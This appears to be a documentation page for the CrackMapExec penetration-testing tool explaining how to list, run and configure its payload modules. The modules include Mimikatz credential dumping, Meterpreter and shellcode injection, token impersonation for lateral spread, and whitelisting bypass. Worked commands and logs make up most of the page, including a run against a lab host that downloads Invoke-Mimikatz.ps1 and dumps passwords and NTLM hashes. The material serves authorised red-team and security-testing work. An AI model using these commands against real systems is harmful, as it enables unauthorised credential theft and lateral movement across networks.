# Using Payload Modules

As of v3.1, the way modules are loaded and used has changed in an effort to make CME more portable and to enable it to be packaged.

# Viewing available modules
Use the ```-L``` flag to view available modules, it will show the names and a short description of each module:
```
#~ crackmapexec -L
06-05-2016 14:08:03 [*] empire_exec          Uses Empire's RESTful API to generate a launcher for the specified listener and executes it
06-05-2016 14:08:03 [*] getgroups            Wrapper for PowerView's Get-NetGroup function
06-05-2016 14:08:03 [*] shellinject          Downloads the specified raw shellcode and injects it into memory using PowerSploit's Invoke-Shellcode.ps1 script
06-05-2016 14:08:03 [*] com_exec             Executes a command using a COM scriptlet to bypass whitelisting
06-05-2016 14:08:03 [*] tokens               Enumerates available tokens using Powersploit's Invoke-TokenManipulation
06-05-2016 14:08:03 [*] getgroupmembers      Wrapper for PowerView's Get-NetGroupMember function
06-05-2016 14:08:03 [*] mimikatz             Executes PowerSploit's Invoke-Mimikatz.ps1 script
06-05-2016 14:08:03 [*] peinject             Downloads the specified DLL/EXE and injects it into memory using PowerSploit's Invoke-ReflectivePEInjection.ps1 script
06-05-2016 14:08:03 [*] tokenrider           Allows for automatic token enumeration, impersonation and mass lateral spread using privileges instead of dumped credentials
06-05-2016 14:08:03 [*] metinject            Downloads the Meterpreter stager and injects it into memory using PowerSploit's Invoke-Shellcode.ps1 script
06-05-2016 14:08:03 [*] getcomputers         Wrapper for PowerView's Get-NetGroup function
06-05-2016 14:08:03 [*] KTHXBYE!
```

# Using a module
Simply specify the module name with the ```-M``` flag:
```
#~ crackmapexec 192.168.10.11 -u Administrator -p 'P@ssw0rd' -M mimikatz
06-05-2016 14:13:59 CME          192.168.10.11:445 WIN7BOX         [*] Windows 6.1 Build 7601 (name:WIN7BOX) (domain:LAB)
06-05-2016 14:13:59 CME          192.168.10.11:445 WIN7BOX         [+] LAB\Administrator:P@ssw0rd (Pwn3d!)
06-05-2016 14:14:01 MIMIKATZ     192.168.10.11:445 WIN7BOX         [+] Executed payload
06-05-2016 14:14:01 MIMIKATZ                                       [*] Waiting on 1 host(s)
06-05-2016 14:14:01 MIMIKATZ     192.168.10.11                     [*] - - "GET /Invoke-Mimikatz.ps1 HTTP/1.1" 200 -
06-05-2016 14:14:07 MIMIKATZ     192.168.10.11                     [*] - - "POST / HTTP/1.1" 200 -
06-05-2016 14:14:07 MIMIKATZ     192.168.10.11                     [+] Found credentials in Mimikatz output (domain\username:password)
06-05-2016 14:14:07 MIMIKATZ     192.168.10.11                     LAB\yomama:e19ccf75ee54e06b06a5907af13cef42
06-05-2016 14:14:07 MIMIKATZ     192.168.10.11                     LAB\WIN7BOX$:00d4ccabafb8a38a99ca6d35914c32b2
06-05-2016 14:14:07 MIMIKATZ     192.168.10.11                     LAB\yomama:P@ssw0rd
06-05-2016 14:14:07 MIMIKATZ     192.168.10.11                     LAB.LOCAL\yomama:P@ssw0rd
06-05-2016 14:14:07 MIMIKATZ     192.168.10.11                     [*] Saved Mimikatz's output to Mimikatz-192.168.10.11-2016-06-05_141407.log
06-05-2016 14:14:16 [*] KTHXBYE!
```

# Viewing module options

Use the ```-M``` flag to specify the module and the ```--show-options``` argument to view the module's supported options:

```
#~ crackmapexec -M mimikatz --show-options
06-05-2016 14:10:33 [*] mimikatz module options:

           COMMAND Mimikatz command to execute (default: 'sekurlsa::logonpasswords')
        
06-05-2016 14:10:33 [*] KTHXBYE!
```

# Using module options

Module options are specified with the ```-o``` flag. All options are specified in the form of KEY=value (msfvenom style)

Example: 

```
crackmapexec 192.168.10.11 -u Administrator -p 'P@ssw0rd' -M mimikatz -o COMMAND=privilege::debug
```